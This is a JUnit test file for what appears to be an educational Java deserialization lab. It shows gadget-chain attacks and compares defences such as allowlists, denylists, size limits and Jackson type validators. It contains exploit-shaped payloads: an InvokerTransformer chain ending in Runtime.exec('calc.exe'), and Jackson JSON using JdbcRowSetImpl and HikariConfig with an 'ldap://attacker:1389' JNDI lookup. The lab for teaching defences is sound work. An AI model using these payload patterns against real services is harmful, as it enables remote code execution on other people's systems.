package visual;

import org.junit.jupiter.api.Test;
import visual.VisualDeserialization.ChainedTransformer;
import visual.VisualDeserialization.ConstantTransformer;
import visual.VisualDeserialization.InstantiateTransformer;
import visual.VisualDeserialization.Invoice;
import visual.VisualDeserialization.InvokerTransformer;
import visual.VisualDeserialization.LookupKey;

import java.io.ByteArrayOutputStream;
import java.io.PrintStream;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.HashMap;
import java.util.List;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNotNull;
import static org.junit.jupiter.api.Assertions.assertNull;
import static org.junit.jupiter.api.Assertions.assertTrue;

class VisualDeserializationTest {

    private static final String HIKARI = "{\"id\":\"A\",\"details\":[\"com.zaxxer.hikari.HikariConfig\","
            + "{\"metricRegistry\":\"ldap://attacker:1389/x\"}]}";

    private String captureTrace(Runnable body) {
        PrintStream original = System.out;
        ByteArrayOutputStream buffer = new ByteArrayOutputStream();
        System.setOut(new PrintStream(buffer, true, StandardCharsets.UTF_8));
        try {
            body.run();
        } finally {
            System.setOut(original);
        }
        return buffer.toString(StandardCharsets.UTF_8);
    }

    private static HashMap<Object, Object> invokerPayload() {
        HashMap<Object, Object> payload = new HashMap<>();
        payload.put(new LookupKey(new ChainedTransformer(
                new ConstantTransformer("java.lang.Runtime"),
                new InvokerTransformer("getRuntime"),
                new InvokerTransformer("exec", "calc.exe")), "k"), "v");
        return payload;
    }

    @Test
    void readObjectRunsBeforeTheObjectIsReturned() {
        String out = captureTrace(() -> {
            VisualDeserialization lab = VisualDeserialization.lab();
            Invoice invoice = lab.readAs(lab.serialize(new Invoice("INV-1", 100)), Invoice.class);
            assertNotNull(invoice);
            assertEquals(100, invoice.amountCents());
        });
        int invoked = out.indexOf("READOBJECT_INVOKED");
        int returned = out.indexOf("OBJECT_RETURNED");
        assertTrue(invoked > 0 && returned > invoked, "readObject must run before the return, got:\n" + out);
    }

    @Test
    void buildingThePayloadOutsideARead_emitsNoGadgetEvents() {
        String out = captureTrace(VisualDeserializationTest::invokerPayload);
        assertFalse(out.contains("GADGET_CALLED"), "put() must stay silent, got:\n" + out);
        assertFalse(out.contains("COMMAND_EXECUTED"), "put() must stay silent, got:\n" + out);
    }

    @Test
    void hashMapReadObjectDrivesTheChainToTheSink() {
        String out = captureTrace(() -> {
            VisualDeserialization lab = VisualDeserialization.lab();
            assertNotNull(lab.readAs(lab.serialize(invokerPayload()), HashMap.class));
        });
        assertTrue(out.contains("HashMap.readObject() -> hash(key)"),
                "the JDK frame must be detected on the stack, got:\n" + out);
        assertTrue(out.contains("COMMAND_EXECUTED"), "the sink must be reached, got:\n" + out);
        assertTrue(out.contains("Runtime.exec(\\\"calc.exe\\\")"), "the command is recorded, got:\n" + out);
    }

    @Test
    void theCastFailsOnlyAfterTheCommandRan() {
        String out = captureTrace(() -> {
            VisualDeserialization lab = VisualDeserialization.lab();
            assertNull(lab.readAs(lab.serialize(invokerPayload()), Invoice.class));
        });
        int command = out.indexOf("COMMAND_EXECUTED");
        int cast = out.indexOf("CAST_FAILED");
        assertTrue(command > 0 && cast > command, "the cast must come after the sink, got:\n" + out);
    }

    @Test
    void anAllowlistRejectsTheFirstForeignClassAndNothingRuns() {
        String out = captureTrace(() -> {
            VisualDeserialization lab = VisualDeserialization.lab();
            lab.useFilter("visual.VisualDeserialization$Invoice;!*");
            assertNotNull(lab.readAs(lab.serialize(new Invoice("INV-2", 5)), Invoice.class));
            assertNull(lab.readAs(lab.serialize(invokerPayload()), Invoice.class));
        });
        assertTrue(out.contains("FILTER_REJECTED"), "HashMap must be rejected, got:\n" + out);
        assertTrue(out.contains("READ_REJECTED"), "the read must abort, got:\n" + out);
        assertFalse(out.contains("GADGET_CALLED"), "no gadget may run, got:\n" + out);
        assertFalse(out.contains("COMMAND_EXECUTED"), "no sink may run, got:\n" + out);
    }

    @Test
    void aDenylistStopsTheKnownGadgetButNotAnotherOne() {
        String out = captureTrace(() -> {
            VisualDeserialization lab = VisualDeserialization.lab();
            lab.useFilter("!visual.VisualDeserialization$InvokerTransformer");
            assertNull(lab.readAs(lab.serialize(invokerPayload()), HashMap.class));
            HashMap<Object, Object> next = new HashMap<>();
            next.put(new LookupKey(new InstantiateTransformer("TrAXFilter", "calc.exe"), "k"), "v");
            assertNotNull(lab.readAs(lab.serialize(next), HashMap.class));
        });
        assertTrue(out.contains("FILTER_REJECTED"), "the known gadget is rejected, got:\n" + out);
        assertTrue(out.contains("\"verdict\":\"undecided\""), "unmatched classes are UNDECIDED, got:\n" + out);
        assertTrue(out.contains("COMMAND_EXECUTED"), "the other gadget reaches the sink, got:\n" + out);
    }

    @Test
    void limitsRejectALongArrayAndADeepGraph() {
        String out = captureTrace(() -> {
            VisualDeserialization lab = VisualDeserialization.lab();
            lab.useFilter("maxarray=1000;maxdepth=10;java.util.ArrayList;java.lang.Object;!*");
            assertNull(lab.readAs(lab.serialize(new byte[5000]), byte[].class));
            List<Object> deep = new ArrayList<>();
            List<Object> cursor = deep;
            for (int i = 0; i < 30; i++) {
                List<Object> inner = new ArrayList<>();
                cursor.add(inner);
                cursor = inner;
            }
            assertNull(lab.readAs(lab.serialize(deep), List.class));
            List<Object> shallow = new ArrayList<>();
            shallow.add(new ArrayList<>());
            assertNotNull(lab.readAs(lab.serialize(shallow), List.class));
        });
        assertTrue(out.contains("maxarray allows"), "the array limit must fire, got:\n" + out);
        assertTrue(out.contains("maxdepth allows"), "the depth limit must fire, got:\n" + out);
    }

    @Test
    void defaultTypingLetsAnUnlistedGadgetDoAJndiLookup() {
        String out = captureTrace(() -> {
            VisualDeserialization lab = VisualDeserialization.lab();
            lab.jacksonDefaultTyping();
            assertNull(lab.readJson("{\"id\":\"A\",\"details\":[\"com.sun.rowset.JdbcRowSetImpl\","
                    + "{\"dataSourceName\":\"ldap://x\",\"autoCommit\":true}]}"));
            assertNotNull(lab.readJson(HIKARI));
        });
        assertTrue(out.contains("prevented for security reasons"), "the denylist blocks JdbcRowSetImpl, got:\n" + out);
        assertTrue(out.contains("JNDI_LOOKUP"), "HikariConfig reaches JNDI, got:\n" + out);
    }

    @Test
    void aValidatorRejectsByNameBeforeAnySetter() {
        String out = captureTrace(() -> {
            VisualDeserialization lab = VisualDeserialization.lab();
            lab.jacksonDefaultTyping("com.shop.");
            assertNull(lab.readJson(HIKARI));
            assertEquals("CardPayment{number=\"1\"}",
                    lab.readJson("{\"id\":\"A\",\"details\":[\"com.shop.CardPayment\",{\"number\":\"1\"}]}"));
        });
        assertTrue(out.contains("PolymorphicTypeValidator denied resolution"), "validator must refuse, got:\n" + out);
        assertFalse(out.contains("JNDI_LOOKUP"), "no lookup may happen, got:\n" + out);
    }

    @Test
    void typeInfoClassDependsOnTheDeclaredTypeAndNameNeverLoadsAClass() {
        String attack = "{\"id\":\"B\",\"details\":{\"@class\":\"com.zaxxer.hikari.HikariConfig\","
                + "\"metricRegistry\":\"ldap://x\"}}";
        String out = captureTrace(() -> {
            VisualDeserialization lab = VisualDeserialization.lab();
            lab.jacksonTypeInfoClass("java.lang.Object");
            assertNotNull(lab.readJson(attack));
            lab.jacksonTypeInfoClass("com.shop.Payment");
            assertNull(lab.readJson(attack));
            lab.jacksonTypeInfoName();
            assertNull(lab.readJson("{\"id\":\"B\",\"details\":{\"@type\":\"com.zaxxer.hikari.HikariConfig\"}}"));
            assertNotNull(lab.readJson("{\"id\":\"B\",\"details\":{\"@type\":\"sbp\",\"phone\":\"1\"}}"));
        });
        assertTrue(out.contains("JNDI_LOOKUP"), "Object base type lets the gadget in, got:\n" + out);
        assertTrue(out.contains("Not a subtype of"), "Payment base type rejects it, got:\n" + out);
        assertTrue(out.contains("known type ids = [card, sbp]"), "NAME rejects unknown ids, got:\n" + out);
    }
}
